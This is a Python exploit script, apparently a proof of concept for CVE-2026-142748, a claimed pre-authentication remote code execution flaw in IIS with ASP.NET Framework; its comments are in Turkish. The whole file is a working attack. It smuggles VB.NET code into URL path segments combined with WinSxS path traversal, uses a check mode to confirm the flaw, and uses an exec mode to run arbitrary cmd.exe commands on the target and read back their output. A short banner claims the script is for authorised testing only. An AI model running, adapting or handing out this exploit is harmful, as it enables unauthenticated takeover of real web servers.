#!/usr/bin/env python3
"""
AKA Canary // IIS — CVE-2026-142748
IIS + ASP.NET Framework Pre-Auth RCE PoC

Yetkili guvenlik testleri icin. Izinsiz kullanim yasadisidir.
"""

import argparse
import os
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit

# ---------------------------------------------------------------------------
# Unicode sabitler
# ---------------------------------------------------------------------------
LS = " "
LQ = "“"
RQ = "”"

RCE_TAG     = "AKACANARY-RCE:"
END_TAG     = "AKACANARY-END"
OUT_FILE    = "o"
ERR_FILE    = "e"
HDR_CMD     = "X-C"
HDR_TOKEN   = "X-NT"

MAX_SEGMENT  = 260
PATH_LIMIT   = 259
DEFAULT_DOTS = 8

WINSXS_PREFIX = "Windows/WinSxS/"
WINSXS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "winsxs.txt")

_SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789"
    "-._~!$'()*+,;=:@&"
)

# ---------------------------------------------------------------------------
# Renk sistemi — kirmizi tema
# ---------------------------------------------------------------------------
_TTY = sys.stdout.isatty()

if _TTY and os.name == "nt":
    try:
        import ctypes
        ctypes.windll.kernel32.SetConsoleMode(
            ctypes.windll.kernel32.GetStdHandle(-11), 7)
    except (AttributeError, OSError):
        pass

class C:
    RST   = "\x1b[0m"
    BOLD  = "\x1b[1m"
    DIM   = "\x1b[2m"
    RED   = "\x1b[31m"
    LRED  = "\x1b[91m"
    DRED  = "\x1b[38;5;124m"
    CRIM  = "\x1b[38;5;196m"
    ORANGE= "\x1b[38;5;208m"
    WHITE = "\x1b[97m"
    GRAY  = "\x1b[90m"
    GREEN = "\x1b[92m"
    YELLOW= "\x1b[93m"
    BG_DRED = "\x1b[48;5;52m"

def c(text, *codes):
    if not _TTY:
        return str(text)
    return "".join(codes) + str(text) + C.RST

def info(msg=""):
    sym = c("●", C.DRED)
    print(f"  {sym} {msg}")

def good(msg=""):
    sym = c("✔", C.GREEN, C.BOLD)
    print(f"  {sym} {msg}")

def bad(msg=""):
    sym = c("✘", C.CRIM, C.BOLD)
    print(f"  {sym} {msg}")

def warn(msg=""):
    sym = c("⚠", C.ORANGE, C.BOLD)
    print(f"  {sym} {msg}")

def header(msg):
    line = c("─" * 56, C.DRED)
    print(f"\n  {line}")
    print(f"  {c(msg, C.WHITE, C.BOLD)}")
    print(f"  {line}")

def result_line(label, value, color=None):
    lbl = c(f"  {label:>12}", C.GRAY)
    val = c(value, *(color or [C.WHITE]))
    print(f"{lbl}  {val}")

def progress(current, total, winsxs_name, status=""):
    bar_w = 24
    filled = int(bar_w * current / total) if total else 0
    bar = c("█" * filled, C.CRIM) + c("░" * (bar_w - filled), C.DRED, C.DIM)
    pct = f"{100*current//total:>3}%" if total else "  0%"
    short = winsxs_name[:35] + "..." if len(winsxs_name) > 38 else winsxs_name
    st = ""
    if status:
        if "200" in status:
            st = c(" ← 200", C.GREEN)
        elif "500" in status:
            st = c(" ← 500", C.ORANGE)
        elif "400" in status:
            st = c(" ← 400", C.CRIM)
        elif "404" in status:
            st = c(" ← 404", C.YELLOW)
        elif "302" in status:
            st = c(" ← 302", C.YELLOW)
        else:
            st = c(f" ← {status[:7]}", C.GRAY)
    sys.stdout.write(f"\r  {bar} {c(pct, C.WHITE)} {c(short, C.GRAY)}{st}    ")
    sys.stdout.flush()

def progress_clear():
    sys.stdout.write("\r" + " " * 100 + "\r")
    sys.stdout.flush()

# ---------------------------------------------------------------------------
# Banner
# ---------------------------------------------------------------------------
BANNER_ART = r"""
                ░█████╗░██╗░░██╗░█████╗░
                ██╔══██╗██║░██╔╝██╔══██╗
                ███████║█████═╝░███████║
                ██╔══██║██╔═██╗░██╔══██║
                ██║░░██║██║░╚██╗██║░░██║
                ╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝
"""

BANNER_SUB = r"""        ░█████╗░░█████╗░███╗░░██╗░█████╗░██████╗░██╗░░░██╗
        ██╔══██╗██╔══██╗████╗░██║██╔══██╗██╔══██╗╚██╗░██╔╝
        ██║░░╚═╝███████║██╔██╗██║███████║██████╔╝░╚████╔╝░
        ██║░░██╗██╔══██║██║╚████║██╔══██║██╔══██╗░░╚██╔╝░░
        ╚█████╔╝██║░░██║██║░╚███║██║░░██║██║░░██║░░░██║░░░
        ░╚════╝░╚═╝░░╚═╝╚═╝░░╚══╝╚═╝░░╚═╝╚═╝░░╚═╝░░░╚═╝░░░
"""

def banner():
    print()
    for line in BANNER_ART.strip("\n").splitlines():
        print(c(line, C.CRIM, C.BOLD))
    for line in BANNER_SUB.strip("\n").splitlines():
        print(c(line, C.DRED))

    tag_line = "   // IIS  •  CVE-2026-142748  •  Pre-Auth RCE"
    print(c(tag_line, C.WHITE, C.BOLD))
    print()

    box_top = c("  ┌" + "─" * 54 + "┐", C.DRED)
    box_mid = c("  │", C.DRED)
    box_bot = c("  └" + "─" * 54 + "┘", C.DRED)
    notice = c(" Sadece yetkili guvenlik testleri icin.              ", C.ORANGE)
    legal  = c(" Izinsiz kullanim yasadisidir.                       ", C.GRAY)

    print(box_top)
    print(f"{box_mid}{notice}{box_mid}")
    print(f"{box_mid}{legal}{box_mid}")
    print(box_bot)
    print()

# ---------------------------------------------------------------------------
# WinSxS
# ---------------------------------------------------------------------------
WINSXS_FALLBACK = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
]

def load_winsxs(path=None):
    path = path or WINSXS_FILE
    try:
        with open(path, encoding="utf-8") as f:
            names, seen = [], set()
            for line in f:
                name = line.split("#", 1)[0].strip()
                if name and name not in seen:
                    seen.add(name)
                    names.append(name)
            return names or list(WINSXS_FALLBACK)
    except OSError:
        return list(WINSXS_FALLBACK)

# ---------------------------------------------------------------------------
# Encoding
# ---------------------------------------------------------------------------
def pct_encode(text):
    out = []
    for ch in text:
        if ch in _SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append("%%%02X" % b)
    return "".join(out)

def validate_segment(text):
    for ch in ("/", "?", "\\", "\r", "\n", "\x00", '"'):
        if ch in text:
            raise ValueError(f"payload'da yasak karakter: {ch!r}")

# ---------------------------------------------------------------------------
# VB.NET injection
# ---------------------------------------------------------------------------
def build_payload(kind, use_colon=True):
    head = (":" if use_colon else "") + RQ + ",1)"

    if kind == "check":
        body = [
            "Dim r=HttpContext.Current.Response",
            "r.Write(" + LQ + RCE_TAG + RQ
            + " & HttpContext.Current.Request.Headers(" + LQ + HDR_TOKEN + RQ + ")"
            + " & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
            "r.End",
        ]
    elif kind == "spawn":
        cmd_expr = "HttpContext.Current.Request.Headers(" + LQ + HDR_CMD + RQ + ")"
        body = [
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo("
            + LQ + "cmd" + RQ + "," + cmd_expr + ")"
            + "With{.UseShellExecute=False}).WaitForExit()",
        ]
    elif kind == "read":
        body = [
            "Dim r=HttpContext.Current.Response",
            "Dim t=System.IO.Path.GetTempPath",
            "r.WriteFile(t & " + LQ + OUT_FILE + RQ + ")",
            "r.WriteFile(t & " + LQ + ERR_FILE + RQ + ")",
            "r.End",
        ]
    else:
        raise ValueError(f"bilinmeyen payload: {kind!r}")

    lines = [head, "#If P=0", "End Sub", "Shared Sub New",
             *body, "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf"]
    return LS.join(lines)

# ---------------------------------------------------------------------------
# Path builder
# ---------------------------------------------------------------------------
def _make_segment(payload_body, nonce):
    segment = payload_body + LS + "'" + nonce
    validate_segment(segment)
    return segment

def build_universal_path(winsxs_rel, base_path, payload_body, nonce,
                         dots=DEFAULT_DOTS, max_seg=MAX_SEGMENT):
    segment = _make_segment(payload_body, nonce)
    if len(segment) > max_seg:
        raise SystemExit(
            c(f"[!] Segment {len(segment)} > {max_seg} — http.sys 400 donecek.", C.CRIM))

    parts = winsxs_rel.split("/")
    pi_depth = 1 + dots + len(parts) + 1
    pad = "s" * 42

    return (
        base_path.rstrip("/")
        + "/(X(A))/" + pct_encode(segment)
        + "/..." * dots + "/" + winsxs_rel
        + "/" + pad
        + "/..?" + "\\.." * pi_depth
        + "?x"
    )

# ---------------------------------------------------------------------------
# HTTP client
# ---------------------------------------------------------------------------
class NetError(Exception):
    pass

def _connect(host, port, timeout):
    try:
        return socket.create_connection((host, port), timeout=timeout)
    except socket.gaierror as e:
        raise NetError(f"DNS cozumlenemedi: {host}")
    except socket.timeout:
        raise NetError(f"Baglanti zaman asimi: {host}:{port}")
    except ConnectionRefusedError:
        raise NetError(f"Baglanti reddedildi: {host}:{port}")
    except OSError as e:
        raise NetError(f"Baglanti hatasi: {host}:{port} — {e}")

def _recv_all(sock, timeout):
    sock.settimeout(timeout)
    chunks = []
    while True:
        try:
            data = sock.recv(65536)
        except (socket.timeout, OSError):
            break
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks)

def _dechunk(body):
    out, rest = [], body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return b"".join(out)
        out.append(rest[:size])
        rest = rest[size + 2:]
    return b"".join(out)

def http_get(target, path, headers=None, timeout=15.0, verify_tls=False, proxy=None):
    u = urlsplit(target)
    if u.scheme not in ("http", "https") or not u.hostname:
        raise SystemExit("Hedef http(s)://host[:port] formatinda olmali")

    is_tls = u.scheme == "https"
    host = u.hostname
    port = u.port or (443 if is_tls else 80)

    req_lines = [
        f"GET {path} HTTP/1.1",
        f"Host: {u.netloc}",
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Accept: */*",
        "Accept-Encoding: identity",
        "Connection: close",
    ]
    for k, v in (headers or {}).items():
        req_lines.append(f"{k}: {v}")
    raw_req = ("\r\n".join(req_lines) + "\r\n\r\n").encode("ascii")

    if proxy:
        ph, _, pp = proxy.partition(":")
        conn = _connect(ph, int(pp or 8080), timeout)
        if is_tls:
            conn.sendall(
                f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n"
                .encode("ascii"))
            resp = b""
            while b"\r\n\r\n" not in resp:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                resp += chunk
    else:
        conn = _connect(host, port, timeout)

    try:
        if is_tls:
            ctx = ssl.create_default_context()
            if not verify_tls:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            try:
                conn = ctx.wrap_socket(conn, server_hostname=host)
            except ssl.SSLError as e:
                raise NetError(f"TLS hatasi: {e}")
        conn.settimeout(timeout)
        conn.sendall(raw_req)
        return _recv_all(conn, timeout)
    finally:
        try:
            conn.close()
        except OSError:
            pass

def parse_response(raw):
    head, _, body = raw.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        body = _dechunk(body)
    return head.decode("latin-1"), body

# ---------------------------------------------------------------------------
# Diagnostik
# ---------------------------------------------------------------------------
def diagnose(status, body=""):
    if "IpRestrictionModule" in body:
        return "IP kisitlamasi — kaynak IP beyaz listede degil."
    if "RequestFilteringModule" in body:
        return "RequestFilteringModule URL'yi engelledi."
    if "400" in status:
        return "400: targetFramework >= 4.6.2 veya ASP.NET Framework degil."
    if "404" in status:
        return "404: WinSxS dizin adi eslesmiyor. --winsxs ile belirtin."
    if "500" in status:
        return "500: Derlendi ama hata — hedef yamali olabilir."
    if "302" in status:
        return "302: Kimlik dogrulama gerekiyor veya dosya yok."
    if "403" in status:
        return "403: IIS veya WAF engeli."
    return "Bilinmeyen durum — --verbose ile inceleyin."

# ---------------------------------------------------------------------------
# check
# ---------------------------------------------------------------------------
def cmd_check(args):
    nonce = args.nonce or uuid.uuid4().hex[:8]
    token = uuid.uuid4().hex
    payload = build_payload("check", use_colon=True)
    targets = _resolve_targets(args)

    header("ZAFIYET DOGRULAMA")
    result_line("Hedef", args.target, [C.WHITE, C.BOLD])
    result_line("Teknik", "universal (WinSxS traversal)", [C.GRAY])
    result_line("Token", token[:16] + "...", [C.DRED])
    result_line("Adaylar", f"{len(targets)} WinSxS dizini", [C.ORANGE])
    print()

    counts = {}
    last_body_text = ""

    for i, winsxs_rel in enumerate(targets):
        path = build_universal_path(
            winsxs_rel, args.base_path, payload, nonce,
            dots=args.dots, max_seg=args.max_segment)

        if args.dry_run:
            print(c(f"  GET ", C.DRED) + c(path[:120] + "...", C.GRAY))
            continue

        short = winsxs_rel.split("/")[-2] if "/" in winsxs_rel else winsxs_rel
        progress(i + 1, len(targets), short)

        try:
            raw = http_get(args.target, path,
                           headers={HDR_TOKEN: token},
                           timeout=args.timeout,
                           verify_tls=args.verify_tls,
                           proxy=args.proxy)
        except NetError as e:
            progress_clear()
            bad(str(e))
            return 1

        head_str, body = parse_response(raw)
        status = head_str.split("\r\n", 1)[0] if head_str else "(yanit yok)"
        text = body.decode("latin-1", "replace")
        last_body_text = text
        counts[status] = counts.get(status, 0) + 1

        progress(i + 1, len(targets), short, status)

        if args.verbose:
            progress_clear()
            print(c("  --- head ---", C.GRAY))
            print(c(head_str[:500], C.DIM))
            print(c(f"  --- body ({len(body)} bytes) ---", C.GRAY))
            print(c(text[:800], C.DIM))

        marker = RCE_TAG + token + ":"
        if marker in text:
            machine = text.split(marker, 1)[1]
            machine = re.split(r"[\s<>&\"']", machine, 1)[0]
            progress_clear()
            _print_vuln_box(machine, args.target)
            return 0

    progress_clear()

    if args.dry_run:
        return 0

    _print_fail_box(counts, last_body_text, len(targets))
    return 1


def _print_vuln_box(machine, target):
    w = 56
    print()
    print(c("  " + "█" * w, C.CRIM))
    print(c("  █", C.CRIM) + c("                                                      ", C.BG_DRED) + c("█", C.CRIM))
    print(c("  █", C.CRIM) + c("    ☢  VULNERABLE — RCE DOGRULANDI                  ", C.BG_DRED, C.WHITE, C.BOLD) + c("█", C.CRIM))
    print(c("  █", C.CRIM) + c("                                                      ", C.BG_DRED) + c("█", C.CRIM))
    print(c("  " + "█" * w, C.CRIM))
    print()
    result_line("Hedef", target, [C.LRED, C.BOLD])
    result_line("Makine", machine, [C.GREEN, C.BOLD])
    result_line("Durum", "Pre-Auth RCE onaylandi", [C.CRIM, C.BOLD])
    print()


def _print_fail_box(counts, last_body, total):
    print()
    sep = c("  " + "─" * 56, C.DRED)
    print(sep)
    bad(c("Zafiyet dogrulanamadi", C.CRIM, C.BOLD))
    if counts:
        top = max(counts, key=counts.get)
        info(f"{total} aday denendi, en sik: {c(top[:30], C.ORANGE)} ({counts[top]}x)")
        warn(diagnose(top, last_body))
    print(sep)
    print()

# ---------------------------------------------------------------------------
# exec
# ---------------------------------------------------------------------------
def _build_cmdline(command):
    redirect = f" > %TEMP%\\{OUT_FILE} 2> %TEMP%\\{ERR_FILE}"
    return f"/c ({command}){redirect} & echo {END_TAG}>>%TEMP%\\{OUT_FILE}"

def _decode_output(data):
    for enc in ("utf-8", "cp1254", "cp1252", "cp437"):
        try:
            return data.decode(enc)
        except UnicodeDecodeError:
            continue
    return data.decode("latin-1", "replace")

def cmd_exec(args):
    spawn_payload = build_payload("spawn", use_colon=True)
    read_payload = build_payload("read", use_colon=True)
    targets = _resolve_targets(args)

    header("KOMUT CALISTIRMA")
    result_line("Hedef", args.target, [C.WHITE, C.BOLD])
    result_line("Komut", args.cmd, [C.LRED, C.BOLD])
    result_line("Adaylar", f"{len(targets)} WinSxS dizini", [C.ORANGE])
    print()

    if args.dry_run:
        nonce = args.nonce or "deadbeef"
        cmdline = _build_cmdline(args.cmd)
        print(c("  ┌─ Request 1: spawn", C.DRED))
        path = build_universal_path(targets[0], args.base_path,
                                     spawn_payload, nonce,
                                     dots=args.dots, max_seg=args.max_segment)
        print(c(f"  │ GET ", C.DRED) + c(path[:100] + "...", C.GRAY))
        print(c(f"  │ {HDR_CMD}: ", C.DRED) + c(cmdline, C.GRAY))
        print(c("  └─", C.DRED))
        print()
        print(c("  ┌─ Request 2: read", C.DRED))
        path = build_universal_path(targets[0], args.base_path,
                                     read_payload, nonce + "r",
                                     dots=args.dots, max_seg=args.max_segment)
        print(c(f"  │ GET ", C.DRED) + c(path[:100] + "...", C.GRAY))
        print(c("  └─", C.DRED))
        return 0

    cmdline = _build_cmdline(args.cmd)
    viable = 0

    for i, winsxs_rel in enumerate(targets):
        nonce = uuid.uuid4().hex[:8]
        short = winsxs_rel.split("/")[-2] if "/" in winsxs_rel else winsxs_rel

        # spawn
        path1 = build_universal_path(
            winsxs_rel, args.base_path, spawn_payload, nonce,
            dots=args.dots, max_seg=args.max_segment)

        progress(i + 1, len(targets), short, "spawn...")

        try:
            raw1 = http_get(args.target, path1,
                            headers={HDR_CMD: cmdline},
                            timeout=args.timeout,
                            verify_tls=args.verify_tls,
                            proxy=args.proxy)
        except NetError as e:
            progress_clear()
            bad(str(e))
            return 1

        head1, _ = parse_response(raw1)
        status1 = head1.split("\r\n", 1)[0] if head1 else ""
        progress(i + 1, len(targets), short, status1)

        if " 200 " not in status1 and " 500 " not in status1:
            continue

        viable += 1

        # read
        for attempt in range(args.read_retries):
            nonce_r = uuid.uuid4().hex[:8]
            path2 = build_universal_path(
                winsxs_rel, args.base_path, read_payload, nonce_r,
                dots=args.dots, max_seg=args.max_segment)

            progress(i + 1, len(targets), short, f"read ({attempt+1})...")

            raw2 = http_get(args.target, path2,
                            timeout=args.timeout,
                            verify_tls=args.verify_tls,
                            proxy=args.proxy)

            _, body2 = parse_response(raw2)
            text = _decode_output(body2)

            if END_TAG in text:
                stdout, _, rest = text.partition(END_TAG)
                stdout = stdout.rstrip("\r\n")
                progress_clear()

                _print_exec_result(args.target, args.cmd, stdout, rest.strip())
                return 0

            time.sleep(args.read_delay)

    progress_clear()
    print()
    sep = c("  " + "─" * 56, C.DRED)
    print(sep)
    if viable == 0:
        bad("Hicbir aday derleme asamasina geciremedi.")
        warn("Hedef yamali, targetFramework >= 4.6.2 veya .NET Framework degil.")
    else:
        bad("Komut calistirildi ama cikti okunamadi.")
        warn("%TEMP% yazilamiyor veya EDR komutu engellemis olabilir.")
    print(sep)
    return 1


def _print_exec_result(target, cmd, stdout, stderr):
    print()
    sep = c("  " + "─" * 56, C.DRED)
    print(sep)
    good(c("Komut basariyla calistirildi", C.GREEN, C.BOLD))
    result_line("Hedef", target, [C.LRED])
    result_line("Komut", cmd, [C.WHITE, C.BOLD])
    print(sep)

    if stdout:
        print()
        for line in stdout.splitlines():
            print(c("  │ ", C.DRED) + line)
    if stderr:
        print()
        for line in stderr.splitlines():
            print(c("  │ ", C.ORANGE) + c(line, C.YELLOW))

    print(sep)
    print()

# ---------------------------------------------------------------------------
# Hedef listesi
# ---------------------------------------------------------------------------
def _resolve_targets(args):
    if args.winsxs:
        dirs = args.winsxs
    else:
        dirs = load_winsxs(args.winsxs_file)
    out = []
    for entry in dirs:
        entry = entry.replace("\\", "/")
        if "/" in entry:
            out.append(entry)
        else:
            out.append(WINSXS_PREFIX + entry + "/default.aspx")
    return out

# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def build_cli():
    parser = argparse.ArgumentParser(
        prog="nemesiis.py",
        description=c("AKA Canary // IIS", C.CRIM, C.BOLD)
                    + " — CVE-2026-142748 PoC",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Ornekler:\n"
            "  python nemesiis.py check -t https://hedef.com\n"
            "  python nemesiis.py exec  -t https://hedef.com -c \"whoami /all\"\n"
            "  python nemesiis.py check -t https://hedef.com --dry-run --verbose\n"
        ))

    sub = parser.add_subparsers(dest="mode", required=True)

    def common(p):
        p.add_argument("-t", "--target", required=True, help="Hedef URL")
        p.add_argument("--base-path", default="/", help="Uygulama sanal dizini")
        p.add_argument("--winsxs", action="append", metavar="DIR",
                       help="WinSxS dizin adi (tekrarlanabilir)")
        p.add_argument("--winsxs-file", metavar="PATH",
                       help="WinSxS aday listesi dosyasi")
        p.add_argument("--dots", type=int, default=DEFAULT_DOTS,
                       help=f"'...' segment sayisi (varsayilan: {DEFAULT_DOTS})")
        p.add_argument("--max-segment", type=int, default=MAX_SEGMENT,
                       help=f"Maks URL segment uzunlugu (varsayilan: {MAX_SEGMENT})")
        p.add_argument("--nonce", help="8 hex karakter nonce")
        p.add_argument("--timeout", type=float, default=15.0, help="Zaman asimi (sn)")
        p.add_argument("--verify-tls", action="store_true", help="TLS dogrulama")
        p.add_argument("--proxy", metavar="HOST:PORT", help="HTTP proxy")
        p.add_argument("--verbose", action="store_true", help="Detayli cikti")
        p.add_argument("--dry-run", action="store_true", help="Gonder olmadan yazdir")

    p_check = sub.add_parser("check", help="Zafiyet dogrulama")
    common(p_check)
    p_check.set_defaults(func=cmd_check)

    p_exec = sub.add_parser("exec", help="Komut calistirma")
    common(p_exec)
    p_exec.add_argument("-c", "--cmd", required=True, help="Komut")
    p_exec.add_argument("--read-retries", type=int, default=3,
                        help="Cikti okuma deneme sayisi")
    p_exec.add_argument("--read-delay", type=float, default=0.5,
                        help="Okuma denemeleri arasi bekleme (sn)")
    p_exec.set_defaults(func=cmd_exec)

    return parser

def main():
    args = build_cli().parse_args()
    banner()

    if args.nonce and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        raise SystemExit(c("[!] --nonce 8 haneli kucuk hex olmali", C.CRIM))

    try:
        return args.func(args)
    except NetError as e:
        bad(str(e))
        return 1
    except KeyboardInterrupt:
        progress_clear()
        warn("Iptal edildi")
        return 130

if __name__ == "__main__":
    sys.exit(main())
